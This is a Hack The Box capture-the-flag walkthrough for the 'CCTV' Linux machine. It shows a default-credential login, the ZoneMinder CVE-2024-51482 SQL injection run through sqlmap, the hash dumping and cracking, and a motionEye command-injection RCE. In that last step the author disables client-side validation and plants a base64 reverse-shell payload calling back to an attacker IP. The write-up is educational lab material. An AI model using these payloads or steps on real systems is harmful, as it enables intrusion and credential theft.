---
layout: default
title: CCTV Walkthrough
---

# CCTV - Hack The Box

![Banner](assets/images/banner.png)

**Difficulty:** Medium  
**OS:** Linux  
**Author:** Isaac Karanja

---

## Attack Path

```mermaid
flowchart TD

A[Default Credentials]
--> B[ZoneMinder]

B --> C[CVE-2024-51482 SQLi]

C --> D[Dump Hashes]

D --> E[Crack Passwords]

E --> F[SSH Access]

F --> G[motionEye]

G --> H[CVE-2025-60787]

H --> I[Root Shell]





Connected the machine with my KaLi linux attack machine via vpn.
Scaned the given ip using nmap to see the services and open ports available in the network.You can also use rustscan to do the same

'''
┌──(root㉿Lupah)-[/home/d34ult/Desktop/ctfs/cctv_machine(htb)]
└─# nmap -sS -sC -sV -Pn 10.129.35.128
Starting Nmap 7.99 ( https://nmap.org ) at 2026-06-23 05:30 -0400
Nmap scan report for 10.129.35.128
Host is up (0.30s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|_  256 76:1d:73:98:fa:05:f7:0b:04:c2:3b:c4:7d:e6:db:4a (ECDSA)
80/tcp open  http    Apache httpd 2.4.58
|_http-title: Did not follow redirect to http://cctv.htb/
Service Info: Host: default; OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 256.84 seconds
                                                                                                                    
┌──(root㉿Lupah)-[/home/d34ult/Desktop/ctfs/cctv_machine(htb)]

'''

Discovered two open ports,22(ssh) and 80(http).
Added the IP to my /etc/hosts to check out the website in the browser.i was directed to cctv.htb site.

Inspected the page and saw a login page named "staff login" and Boom! i was directed to the staff login page.
I typed "admin" as username and password coz why not?.And i was able to log in as admin,in a Zoneminder homepage.

I did some recon about zoneminder and i discovered that 
Zoneminder is an open-source video surveillance software that allows you to monitor and manage security cameras. It supports various types of cameras, including IP cameras, USB webcams, and analog cameras.

I continued inspecting the page and saw that the version was displayed on the top right of home page.The version was v1.37.63.

Knowing the version,i decided to do some enum about the version of the zoneminder software,to look for some vulnerabilities.I simply searched "zoneminder v1.37.63" on the browser.

I found out that ZoneMinder v1.37.63 is primarily affected by CVE-2024-51482, a critical boolean-based SQL injection vulnerability in the web/ajax/event.php component. This flaw allows authenticated attackers to inject unsanitized SQL commands, severely compromising the system's confidentiality, integrity, and availability

As i continued my recon,i discovered a public github repo '''https://github.com/BwithE/CVE-2024-51482.git''', which explained more about the vulnerability(blind sql injection) and also provided a script that would help to test and exploit the vulnerability.

I cloned the repo to my atack machine

# Clone the repository
git clone https://github.com/BwithE/CVE-2024-51482.git
cd CVE-2024-51482

# Make the script executable
chmod +x CVE-2024-51482.py

# Install required dependencies
pip3 install requests

After setting things all up for the testing and exploit,i now moved to the next phase which is testing if target is vulnerable

The target is vulnerable
┌──(root㉿Lupah)-[/home/…/Desktop/ctfs/cctv_machine(htb)/CVE-2024-51482]
└─# python3 poc.py -i 10.129.35.128 -u admin -p admin --test
[*] CVE-2024-51482 - ZoneMinder Blind SQL Injection Exploit
[*] Target: 10.129.35.128

[*] Logging in as 'admin' on 10.129.35.128...
[+] Login successful
[*] Measuring baseline response time...
[-] Connection error
[*] Baseline median: 2.331s
[*] Testing vulnerability with 2s sleep...
[*] Response time: 3.99s
[+] Target is vulnerable!
[+] Target is vulnerable!
                                                                                                                    
┌──(root㉿Lupah)-[/home/…/Desktop/ctfs/cctv_machine(htb)/CVE-2024-51482]
└─# 

Then i moved to the discovery phase to see all the databases.The script seemed not to work,so i moved on to looking for more ways to exploit,rather than blindly using a script.

──(root㉿Lupah)-[/home/…/Desktop/ctfs/cctv_machine(htb)/CVE-2024-51482]
└─# python3 CVE-2024-51482.py -i 10.129.35.128 -u admin -p admin --discover
[*] CVE-2024-51482 - ZoneMinder Blind SQL Injection Exploit
[*] Target: 10.129.35.128

[*] Logging in as 'admin' on 10.129.35.128...
[+] Login successful
[*] Measuring baseline response time...
[*] Baseline median: 0.640s
[*] Testing vulnerability with 2s sleep...
[*] Response time: 0.72s
[-] Target does not appear vulnerable
[-] Target not vulnerable. Exiting.
                                                                                                                    
┌──(root㉿Lupah)-[/home/…/Desktop/ctfs/cctv_machine(htb)/CVE-2024-51482]
└─# 


I decided to manually testing the vulnerablility.First grabbed the authenticated session cookie (ZMSESSID) from the browser’s dev tools storage section.

The session cookie bieng `igqhpa2qqrt72n085pmfq65v98`, we hit the vulnerable endpoint directly with curl:

curl -v -b "ZMSESSID=<cookie>" "http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1"

The URL path (?view=request&request=event&action=removetag&tid=1) comes straight from the CVE details. The vulnerability specifically targets the tid parameter in ZoneMinder’s event tag removal endpoint. The response comes back clean:

─(root㉿Lupah)-[/home/…/Desktop/ctfs/cctv_machine(htb)/CVE-2024-51482]
└─# curl -v -b "ZMSESSID=igqhpa2qqrt72n085pmfq65v98" "http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1"
* Host cctv.htb:80 was resolved.
* IPv6: (none)
* IPv4: 10.129.35.128
*   Trying 10.129.35.128:80...
* Established connection to cctv.htb (10.129.35.128 port 80) from 10.10.15.236 port 51436 
* using HTTP/1.x
> GET /zm/index.php?view=request&request=event&action=removetag&tid=1 HTTP/1.1
> Host: cctv.htb
> User-Agent: curl/8.19.0
> Accept: */*
> Cookie: ZMSESSID=igqhpa2qqrt72n085pmfq65v98
> 
* Request completely sent off
< HTTP/1.1 200 OK
< Date: Tue, 23 Jun 2026 15:06:01 GMT
< Server: Apache/2.4.58 (Ubuntu)
< Expires: Thu, 19 Nov 1981 08:52:00 GMT
< Cache-Control: no-store, no-cache, must-revalidate
< Pragma: no-cache
< Set-Cookie: zmSkin=classic; expires=Thu, 01 May 2036 15:06:01 GMT; Max-Age=311040000; path=/; SameSite=Strict
< Set-Cookie: zmCSS=base; expires=Thu, 01 May 2036 15:06:01 GMT; Max-Age=311040000; path=/; SameSite=Strict
< Content-Length: 28
< Content-Type: application/json
< 
* Connection #0 to host cctv.htb:80 left intact
{"result":"Ok","response":0}                                                                                                                    
┌──(root㉿Lupah)-[/home/…/Desktop/ctfs/cctv_machine(htb)/CVE-2024-51482]
└─# 

The response comes back clean:

< HTTP/1.1 200 OK
...
{"result":"Ok","response":0}
So we know the endpoint is reachable with our authentication. Good.

                       Exploiting with sqlmap
Now let’s let sqlmap do the heavy lifting. We pass the URL with our session cookie and crank up the level and risk:

sqlmap -u "http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1" \
  --cookie="ZMSESSID=<cookie>" --batch --level=3 --risk=3
  
  
 sqlmap identified the tid parameter as time-based blind injectable:
──(root㉿Lupah)-[/home/…/Desktop/ctfs/cctv_machine(htb)/CVE-2024-51482]
└─# sqlmap -u "http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1" \
  --cookie="ZMSESSID=igqhpa2qqrt72n085pmfq65v98" --batch --level=3 --risk=3
        ___
       __H__
 ___ ___["]_____ ___ ___  {1.10.5#stable}
|_ -| . [.]     | .'| . |
|___|_  [(]_|_|_|__,|  _|
      |_|V...       |_|   https://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting @ 11:09:18 /2026-06-23/

[11:09:19] [INFO] resuming back-end DBMS 'mysql' 
[11:09:19] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: tid (GET)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: view=request&request=event&action=removetag&tid=1 AND (SELECT 4475 FROM (SELECT(SLEEP(5)))rkYM)
---
[11:09:20] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Ubuntu
web application technology: Apache 2.4.58
back-end DBMS: MySQL >= 5.0.12
[11:09:20] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/cctv.htb'

[*] ending @ 11:09:20 /2026-06-23/

                                                                                                                    
┌──(root㉿Lupah)-[/home/…/Desktop/ctfs/cctv_machine(htb)/CVE-2024-51482]
└─# 


           Dumping Credentials
 With the injection confirmed, we target the zm.Users table directly to extract credentials:

sqlmap -u "http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1" \
  --cookie="ZMSESSID=<cookie>" --batch -D zm -T Users -C Username,Password --dump

(Just so you know,Time-based blind injection is painfully slow. Every single character requires multiple requests with timed delays. Sessions can expire mid-extraction, so keep an eye on that cookie.)

sqlmap extracted three users:

Username	Password (Bcrypt Hash)
superadmin	$2y$10$cmytVWFRnt1XfqsItsJRVe/ApxWxcIFQcURnm5N.rhlULwM0jrtbm
mark	$2y$10$prZGnazejKcuTv5bKNexXOgLyQaok0hq07LW7AJ/QNqZolbXKfFG.
admin	$2y$10$t5z8uIT.n9uCdHCNidcLf.39T1Ui9nrlCkdXrzJMnJgkTiAvRUM6m


These are bcrypt hashes (the $2y$10$ prefix gives it away). I throw them all into a file called hashed.txt and let hashcat go to work:

  GNU nano 9.0                                         hashed.txt                                                   
$2y$10$t5z8uIT.n9uCdHCNidcLf.39T1Ui9nrlCkdXrzJMnJgkTiAvRUM6m
$2y$10$prZGnazejKcuTv5bKNexXOgLyQaok0hq07LW7AJ/QNqZolbXKfFG.
$2y$10$cmytVWFRnt1XfqsItsJRVe/ApxWxcIFQcURnm5N.rhlULwM0jrtbm






















                                                  [ Read 3 lines ]
^G Help         ^O Write Out    ^F Where Is     ^K Cut          ^T Execute      ^C Location     M-U Undo
^X Exit         ^R Read File    ^\ Replace   



hashcat cracks two of the three:

Username	Password
mark	opensesame
admin	admin

I tried to check if the user mark reused the password fo ssh.And sure enough our guess was right.

┌──(d34ult㉿Lupah)-[~/Desktop/ctfs/cctv_machine(htb)]
└─$ ssh mark@cctv.htb                                                 
mark@cctv.htb's password: 
Welcome to Ubuntu 24.04.4 LTS (GNU/Linux 6.8.0-111-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Tue 23 Jun 15:18:42 UTC 2026

  System load:           0.04
  Usage of /:            77.1% of 8.70GB
  Memory usage:          30%
  Swap usage:            0%
  Processes:             256
  Users logged in:       0
  IPv4 address for eth0: 10.129.35.128
  IPv6 address for eth0: dead:beef::a0de:adff:fe83:f66c


Expanded Security Maintenance for Applications is not enabled.

144 updates can be applied immediately.
94 of these updates are standard security updates.
To see these additional updates run: apt list --upgradable

15 additional security updates can be applied with ESM Apps.
Learn more about enabling ESM Apps service at https://ubuntu.com/esm


The list of available updates is more than a week old.
To check for new updates run: sudo apt update
mark@cctv:~$ 


Now that am in via ssh,i started looking around for some juicy information

unluckily,the user flag was not located in /home/mark.But i saw another folder /home/sa_mark, where i suspected the flag to be located in

mark@cctv:~$ ls -la
total 36
drwxr-x--- 5 mark mark 4096 Mar  2 09:49 .
drwxr-xr-x 4 root root 4096 Mar  2 09:49 ..
lrwxrwxrwx 1 root root    9 Feb 13 10:01 .bash_history -> /dev/null
-rw-r--r-- 1 mark mark  220 Mar 31  2024 .bash_logout
-rw-r--r-- 1 mark mark 3771 Mar 31  2024 .bashrc
drwx------ 2 mark mark 4096 Mar  2 09:49 .cache
drwx------ 3 mark mark 4096 Mar  2 09:49 .gnupg
-rw-r--r-- 1 mark mark  807 Mar 31  2024 .profile
drwx------ 2 mark mark 4096 Mar  2 09:49 .ssh
-rw-rw-r-- 1 mark mark  165 Sep 14  2025 .wget-hsts
mark@cctv:~$ cd /home
mark@cctv:/home$ ls -la
total 16
drwxr-xr-x  4 root    root    4096 Mar  2 09:49 .
drwxr-xr-x 23 root    root    4096 Mar  2 09:49 ..
drwxr-x---  5 mark    mark    4096 Mar  2 09:49 mark
drwxr-x---  4 sa_mark sa_mark 4096 Mar  2 09:49 sa_mark
mark@cctv:/home$ cd sa_mark
-bash: cd: sa_mark: Permission denied
mark@cctv:/home$ 


Then i moved to another phase which is lateral movement and privillege escallation.
Firstly,i started with internal enumaration by checking the listening services.

mark@cctv:~$ ss -tlnp
State        Recv-Q       Send-Q             Local Address:Port               Peer Address:Port       Process       
LISTEN       0            151                    127.0.0.1:3306                    0.0.0.0:*                        
LISTEN       0            4096                  127.0.0.54:53                      0.0.0.0:*                        
LISTEN       0            4096                   127.0.0.1:1935                    0.0.0.0:*                        
LISTEN       0            4096                     0.0.0.0:22                      0.0.0.0:*                        
LISTEN       0            4096                   127.0.0.1:7999                    0.0.0.0:*                        
LISTEN       0            70                     127.0.0.1:33060                   0.0.0.0:*                        
LISTEN       0            4096                   127.0.0.1:8554                    0.0.0.0:*                        
LISTEN       0            4096                   127.0.0.1:8888                    0.0.0.0:*                        
LISTEN       0            4096               127.0.0.53%lo:53                      0.0.0.0:*                        
LISTEN       0            128                    127.0.0.1:8765                    0.0.0.0:*                        
LISTEN       0            4096                   127.0.0.1:9081                    0.0.0.0:*                        
LISTEN       0            511                            *:80                            *:*                        
LISTEN       0            4096                        [::]:22                         [::]:*                        
mark@cctv:~$ 

I did some investigation on each of these ports listed and i was able to discover 2 interesting ones: 
		
	Port	Service
	8765	motionEye 0.43.1b4 (CCTV web UI)
	8888	MediaMTX media server

I used curl to fingerprint the services:
mark@cctv:~$ curl -I 127.0.0.1:8765 
HTTP/1.1 200 OK
Server: motionEye/0.43.1b4
Content-Type: text/html; charset=UTF-8
Date: Tue, 23 Jun 2026 15:31:51 GMT
Etag: "da39a3ee5e6b4b0d3255bfef95601890afd80709"
Content-Length: 0

mark@cctv:~$ 

mark@cctv:~$ curl -I 127.0.0.1:8888
HTTP/1.1 404 Not Found
Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: *
Content-Type: text/plain
Server: mediamtx
Date: Tue, 23 Jun 2026 15:32:53 GMT
Content-Length: 18
mark@cctv:~$ 


Now i shifted my focus on motionEye 0.43.1b4 (CCTV web UI),which is an open-source CCTV management web UI.
Since It’s only listening on localhost, so to access it from our attack box we set up an SSH tunnel:
 
 ssh: connect to host 10.129.244.156 port 22: No route to host
mark@cctv:~$ ssh -L 8765:127.0.0.1:8765 mark@cctv.htb
The authenticity of host 'cctv.htb (127.0.0.1)' can't be established.
ED25519 key fingerprint is SHA256:KrrHjS+nu1wJEfv1/NxT1fI+ODJaSRdJtFg201G+tO0.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added 'cctv.htb' (ED25519) to the list of known hosts.
mark@cctv.htb's password: 
bind [127.0.0.1]:8765: Address already in use
Welcome to Ubuntu 24.04.4 LTS (GNU/Linux 6.8.0-111-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Tue 23 Jun 15:37:22 UTC 2026

  System load:           0.07
  Usage of /:            77.1% of 8.70GB
  Memory usage:          30%
  Swap usage:            0%
  Processes:             258
  Users logged in:       1
  IPv4 address for eth0: 10.129.35.128
  IPv6 address for eth0: dead:beef::a0de:adff:fe83:f66c


Expanded Security Maintenance for Applications is not enabled.

144 updates can be applied immediately.
94 of these updates are standard security updates.
To see these additional updates run: apt list --upgradable

15 additional security updates can be applied with ESM Apps.
Learn more about enabling ESM Apps service at https://ubuntu.com/esm


The list of available updates is more than a week old.
To check for new updates run: sudo apt update
Failed to connect to https://changelogs.ubuntu.com/meta-release-lts. Check your Internet connection or proxy settings

Last login: Tue Jun 23 15:18:43 2026 from 10.10.15.236
mark@cctv:~$ 

Now we can open 
http://127.0.0.1:8765 in our browser and we see a login panel.

On further recon i discoverd that motioneye  stores its configuration and database in /etc/motioneye/

mark@cctv:/etc$ cd motioneye
mark@cctv:/etc/motioneye$ ls -la
total 28
drwxr-xr-x   2 motion motion  4096 Nov  7  2025 .
drwxr-xr-x 141 root   root   12288 May 11 11:54 ..
-rw-r--r--   1 motion motion  2287 Nov  8  2025 camera-1.conf
-rw-r--r--   1 motion motion   278 Nov  8  2025 motion.conf
-rw-r--r--   1 motion motion  3012 Nov  7  2025 motioneye.conf
mark@cctv:/etc/motioneye$ cat motion.conf
# @admin_username admin
# @normal_username user
# @admin_password 989c5a8ee87a0e9521ec81a79187d162109282f0
# @lang en
# @enabled on
# @normal_password 


setup_mode off
webcontrol_port 7999
webcontrol_interface 1
webcontrol_localhost on
webcontrol_parms 2

camera camera-1.conf
mark@cctv:/etc/motioneye$ cat motioneye.conf
# path to the configuration directory (must be writable by motionEye)
conf_path /etc/motioneye

# path to the directory where pid files go (must be writable by motionEye)
run_path /run/motioneye

# path to the directory where log files go (must be writable by motionEye)
log_path /var/log/motioneye

# default output path for media files (must be writable by motionEye)
media_path /var/lib/motioneye

# the log level (use quiet, error, warning, info or debug)
log_level info

# the IP address to listen on
# (0.0.0.0 for all interfaces, 127.0.0.1 for localhost)
listen 127.0.0.1

# the TCP port to listen on
port 8765

# path to the motion binary to use (automatically detected if commented)
#motion_binary /usr/bin/motion

# whether motion HTTP control interface listens on
# localhost or on all interfaces
motion_control_localhost true

# the TCP port that motion HTTP control interface listens on
motion_control_port 7999

# interval in seconds at which motionEye checks if motion is running
motion_check_interval 10

# whether to restart the motion daemon when an error occurs while communicating with it
motion_restart_on_errors false

# interval in seconds at which motionEye checks the SMB mounts
mount_check_interval 300

# interval in seconds at which the janitor is called
# to remove old pictures and movies
cleanup_interval 43200

# timeout in seconds to wait for response from a remote motionEye server
remote_request_timeout 10

# timeout in seconds to wait for mjpg data from the motion daemon
mjpg_client_timeout 10

# timeout in seconds after which an idle mjpg client is removed
# (set to 0 to disable)
mjpg_client_idle_timeout 10

# enable SMB shares (requires motionEye to run as root and cifs-utils installed)
smb_shares false

# the directory where the SMB mount points will be created
smb_mount_root /media

# path to the wpa_supplicant.conf file
# (enable this to configure wifi settings from the UI)
#wpa_supplicant_conf /etc/wpa_supplicant.conf

# path to the localtime file
# (enable this to configure the system time zone from the UI)
#local_time_file /etc/localtime

# enables shutdown and rebooting after changing system settings
# (such as wifi settings or time zone)
enable_reboot false

# timeout in seconds to use when talking to the SMTP server
smtp_timeout 60

# timeout in seconds to wait for media files list
list_media_timeout 120

# timeout in seconds to wait for media files list, when sending emails
list_media_timeout_email 10

# timeout in seconds to wait for media files list, when sending a telegram
list_media_timeout_telegram 10

# timeout in seconds to wait for zip file creation
zip_timeout 500

# timeout in seconds to wait for timelapse creation
timelapse_timeout 500

# enable adding and removing cameras from UI
add_remove_cameras true

# enables HTTP basic authentication scheme (in addition to, not instead of the signature mechanism)
http_basic_auth false

# overrides the hostname (useful if motionEye runs behind a reverse proxy)
#server_name motionEye
mark@cctv:/etc/motioneye$ 

From the /etc/motioneye/motion.conf, a username 'admin' has a password '989c5a8ee87a0e9521ec81a79187d162109282f0'

I used the credentials to login to the Motioneye web UI.
BINGO!I was able to log in using the credentials.I landed to a home page
On the settings panel i saw that it was running 
motionEye Version 0.43.1b4
Having knowing the version,i jumped into digging for information about the version and i realized that motionEye Version 0.43.1b4 is primarily affected by an authenticated Remote Code Execution (RCE) vulnerability tracked as CVE-2025-60787. This flaw stems from unsanitized user inputs in configuration parameters (such as image_file_name) that are written directly into configuration files.

The vulnerability works because motionEye passes the image filename through shell evaluation when saving snapshots. If you inject a command substitution like $(...) into the filename, the shell executes it. The catch is that the web UI has frontend JavaScript validation (configUiValid) that blocks special characters. But frontend validation is not security.


Step 1: Open the browser’s Developer Console (F12) and kill the validation:

configUiValid = function() { return true; };
Browser console disabling validation

This forces the UI validation function to always return true, allowing any value to be accepted by the forms.

Step 2: Navigate to Settings > Still Images > Image File Name and replace the default value with our payload:

$(echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC44My85MDAxIDA+JjE= | base64 -d | bash).%Y-%m-%d-%H-%M-%S
Payload injected into Image File Name field

The base64 decodes to:

bash -i >& /dev/tcp/10.10.15.236/9091 0>&1
A standard reverse shell. We use base64 encoding to dodge any remaining character filtering the web app might do on the backend.

Step 3: Start a listener on our attack box: 'nc -lnvp 9091

Step 4: Save the configuration and click the snapshot button on the camera feed to trigger the payload.

The moment motionEye tries to save the image with our malicious filename, the shell evaluates the $(...) substitution and fires the reverse shell.


──(root㉿Lupah)-[/home/d34ult/Desktop/ctfs/cctv_machine(htb)]
└─# nc -lnvp 9091  
Listening on 0.0.0.0 9091
Connection received on 10.129.35.128 33684
bash: cannot set terminal process group (7696): Inappropriate ioctl for device
bash: no job control in this shell
root@cctv:/etc/motioneye# 

Now we are in the system as root.we have done privillage ecsallation.
Bieng the root,now we are able to navigate to 'sa_mark' and Bingo!We found the user flag


root@cctv:/etc/motioneye# ls -la
ls -la
total 28
drwxr-xr-x   2 motion motion  4096 Nov  7  2025 .
drwxr-xr-x 141 root   root   12288 May 11 11:54 ..
-rw-r--r--   1 motion motion  2463 Jun 23 16:18 camera-1.conf
-rw-r--r--   1 motion motion   278 Jun 23 16:18 motion.conf
-rw-r--r--   1 motion motion  3012 Nov  7  2025 motioneye.conf
root@cctv:/etc/motioneye# cd home
cd home
bash: cd: home: No such file or directory
root@cctv:/etc/motioneye# cd /home
cd /home
root@cctv:/home# ls -la
ls -la
total 16
drwxr-xr-x  4 root    root    4096 Mar  2 09:49 .
drwxr-xr-x 23 root    root    4096 Mar  2 09:49 ..
drwxr-x---  5 mark    mark    4096 Mar  2 09:49 mark
drwxr-x---  4 sa_mark sa_mark 4096 Mar  2 09:49 sa_mark
root@cctv:/home# cd sa_mark
cd sa_mark
root@cctv:/home/sa_mark# clear
clear
TERM environment variable not set.
root@cctv:/home/sa_mark# ls -la
ls -la
total 52
drwxr-x--- 4 sa_mark sa_mark  4096 Mar  2 09:49 .
drwxr-xr-x 4 root    root     4096 Mar  2 09:49 ..
lrwxrwxrwx 1 root    root        9 Feb 16 10:47 .bash_history -> /dev/null
drwx------ 2 sa_mark sa_mark  4096 Mar  2 09:49 .cache
drwxrwxr-x 3 sa_mark sa_mark  4096 Mar  2 09:49 .local
-rw-r--r-- 1 root    root    29359 Nov  7  2025 SecureVision Staff Announcement.pdf
-rw-r----- 1 root    sa_mark    33 Jun 23 09:17 user.txt
root@cctv:/home/sa_mark# cat user.txt
cat user.txt
e5214e3d36bfd77d18d076f7cc48e3a3
root@cctv:/home/sa_mark# 

Then navigated to the root directory to get the root flag

root@cctv:/# cd root
cd root
root@cctv:~# ls 
ls 
clean_logs.sh
docker-binaries
files
root.txt
snap
root@cctv:~# cat root.txt
cat root.txt
44e3e9cf74709ecf3bf5332bfa91abc6
root@cctv:~# 

THANKS :)






